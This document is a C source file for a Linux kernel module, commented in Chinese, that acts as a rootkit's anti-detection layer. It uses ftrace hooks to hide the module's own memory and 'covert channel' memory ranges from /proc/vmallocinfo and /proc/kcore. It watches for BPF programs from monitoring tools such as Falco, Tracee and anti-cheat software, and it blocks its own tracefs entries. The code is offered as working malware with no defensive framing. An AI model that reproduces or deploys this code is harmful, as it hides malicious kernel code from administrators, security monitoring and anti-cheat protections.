#include "hide_module.h"
#include <linux/ftrace.h>
#include <linux/kprobes.h>
#include <linux/proc_fs.h>
#include <linux/seq_file.h>
#include <linux/bpf.h>
#include <linux/filter.h>
#include <linux/tracefs.h>
#include <linux/kallsyms.h>
#include <linux/vmap.h>

/* 来自 hide_kernrw.c 和 dfm_mem.c 的对外接口 */
extern bool kern_rw_should_hide_kcore(unsigned long addr, size_t size);
extern bool kern_rw_should_hide_vmalloc(struct vmap_area *va);
extern bool dfm_mem_is_hidden_range(unsigned long addr, size_t size, int pid);

static struct ftrace_hook {
    const char *name;
    void *function;
    void *original;
    struct ftrace_ops ops;
} hooks[] = {
    { "proc_vmallocinfo_show", NULL, NULL, {0} },
    { "proc_kcore_read", NULL, NULL, {0} },
    { "bpf_prog_load", NULL, NULL, {0} },
    { "tracefs_create_file", NULL, NULL, {0} },
};

static int num_hooks = ARRAY_SIZE(hooks);
static bool anti_detect_active = false;

static int hooked_vmallocinfo_show(struct seq_file *m, void *v)
{
    struct module *mod = this_module_ptr;
    struct vmap_area *va = v;

    if (!mod || !va)
        return 0;

    /* 隐藏模块自身内存 */
    if (va->va_start >= (unsigned long)mod->core_layout.base &&
        va->va_end <= (unsigned long)mod->core_layout.base + mod->core_layout.size) {
        return 0;
    }

    /* 隐藏通过隐蔽通道读写过的内存范围 (通用内核读写) */
    if (kern_rw_should_hide_vmalloc(va))
        return 0;

    /* 隐藏 DFM 专用内存读写范围 */
    if (dfm_mem_is_hidden_range(va->va_start, va->va_end - va->va_start, 0))
        return 0;

    return hooks[0].original ? ((int (*)(struct seq_file *, void *))hooks[0].original)(m, v) : 0;
}

static int hooked_kcore_read(struct file *file, char __user *buf, size_t count, loff_t *ppos)
{
    struct module *mod = this_module_ptr;
    loff_t pos = *ppos;
    size_t mod_start, mod_end;

    if (!mod)
        return hooks[1].original ? ((ssize_t (*)(struct file *, char __user *, size_t, loff_t *))hooks[1].original)(file, buf, count, ppos) : -EINVAL;

    mod_start = (loff_t)mod->core_layout.base;
    mod_end = mod_start + mod->core_layout.size;

    /* 跳过模块自身内存 */
    if (pos >= mod_start && pos < mod_end) {
        size_t skip = min(count, mod_end - pos);
        *ppos += skip;
        count -= skip;
        pos = mod_end;
    }

    /* 跳过通用隐蔽通道读写过的内存范围 */
    while (count > 0 && kern_rw_should_hide_kcore(pos, count)) {
        size_t skip = min(count, (size_t)PAGE_SIZE);
        *ppos += skip;
        count -= skip;
        pos += skip;
    }

    /* 跳过 DFM 专用内存读写范围 */
    while (count > 0 && dfm_mem_is_hidden_range(pos, count, 0)) {
        size_t skip = min(count, (size_t)PAGE_SIZE);
        *ppos += skip;
        count -= skip;
        pos += skip;
    }

    if (count == 0)
        return *ppos - pos;

    return hooks[1].original ? ((ssize_t (*)(struct file *, char __user *, size_t, loff_t *))hooks[1].original)(file, buf, count, ppos) : -EINVAL;
}

static int hooked_bpf_prog_load(union bpf_attr *attr)
{
    struct bpf_prog *prog;
    int ret;

    ret = ((int (*)(union bpf_attr *))hooks[2].original)(attr);
    if (ret < 0)
        return ret;

    prog = bpf_prog_get(ret);
    if (!prog)
        return ret;

    if (prog->aux && prog->aux->name &&
        (strstr(prog->aux->name, "anti_cheat") ||
         strstr(prog->aux->name, "falco") ||
         strstr(prog->aux->name, "tracee"))) {
        pr_info("kernel_hide: Detected suspicious BPF program: %s\n", prog->aux->name);
    }

    bpf_prog_put(prog);
    return ret;
}

static int hooked_tracefs_create_file(struct dentry *dentry, umode_t mode,
                                       struct super_block *sb, void *data,
                                       const struct file_operations *fops)
{
    struct module *mod = this_module_ptr;

    if (mod && data == mod) {
        return -EPERM;
    }

    return hooks[3].original ? ((int (*)(struct dentry *, umode_t, struct super_block *, void *, const struct file_operations *))hooks[3].original)(dentry, mode, sb, data, fops) : -EINVAL;
}

static void ftrace_hook_callback(unsigned long ip, unsigned long parent_ip,
                                  struct ftrace_ops *ops, struct ftrace_regs *regs)
{
    struct ftrace_hook *hook = container_of(ops, struct ftrace_hook, ops);

    if (!hook->original)
        return;

    regs->ip = (unsigned long)hook->function;
}

int install_ftrace_hook(struct ftrace_hook *hook)
{
    int ret;

    hook->ops.func = ftrace_hook_callback;
    hook->ops.flags = FTRACE_OPS_FL_SAVE_REGS | FTRACE_OPS_FL_RECURSION_SAFE | FTRACE_OPS_FL_IPMODIFY;

    ret = ftrace_set_filter_ip(&hook->ops, (unsigned long)hook->original, 0, 0);
    if (ret) {
        pr_err("kernel_hide: ftrace_set_filter_ip failed for %s: %d\n", hook->name, ret);
        return ret;
    }

    ret = register_ftrace_function(&hook->ops);
    if (ret) {
        pr_err("kernel_hide: register_ftrace_function failed for %s: %d\n", hook->name, ret);
        ftrace_set_filter_ip(&hook->ops, (unsigned long)hook->original, 1, 0);
        return ret;
    }

    return 0;
}

void remove_ftrace_hook(struct ftrace_hook *hook)
{
    unregister_ftrace_function(&hook->ops);
    ftrace_set_filter_ip(&hook->ops, (unsigned long)hook->original, 1, 0);
}

int setup_anti_detection(void)
{
    struct module *mod = this_module_ptr;
    int ret, i;

    if (!mod || anti_detect_active)
        return 0;

    hooks[0].name = "proc_vmallocinfo_show";
    hooks[0].original = (void *)kallsyms_lookup_name("proc_vmallocinfo_show");
    hooks[0].function = hooked_vmallocinfo_show;

    hooks[1].name = "proc_kcore_read";
    hooks[1].original = (void *)kallsyms_lookup_name("proc_kcore_read");
    hooks[1].function = hooked_kcore_read;

    hooks[2].name = "bpf_prog_load";
    hooks[2].original = (void *)kallsyms_lookup_name("bpf_prog_load");
    hooks[2].function = hooked_bpf_prog_load;

    hooks[3].name = "tracefs_create_file";
    hooks[3].original = (void *)kallsyms_lookup_name("tracefs_create_file");
    hooks[3].function = hooked_tracefs_create_file;

    for (i = 0; i < num_hooks; i++) {
        if (!hooks[i].original) {
            pr_warn("kernel_hide: Symbol %s not found, skipping hook\n", hooks[i].name);
            continue;
        }

        ret = install_ftrace_hook(&hooks[i]);
        if (ret) {
            pr_err("kernel_hide: Failed to install hook for %s: %d\n", hooks[i].name, ret);
        } else {
            pr_info("kernel_hide: Installed ftrace hook for %s\n", hooks[i].name);
        }
    }

    anti_detect_active = true;
    pr_info("kernel_hide: Anti-detection framework activated\n");

    return 0;
}

void cleanup_anti_detection(void)
{
    int i;

    if (!anti_detect_active)
        return;

    for (i = 0; i < num_hooks; i++) {
        if (hooks[i].original) {
            remove_ftrace_hook(&hooks[i]);
        }
    }

    anti_detect_active = false;
    pr_info("kernel_hide: Anti-detection framework deactivated\n");
}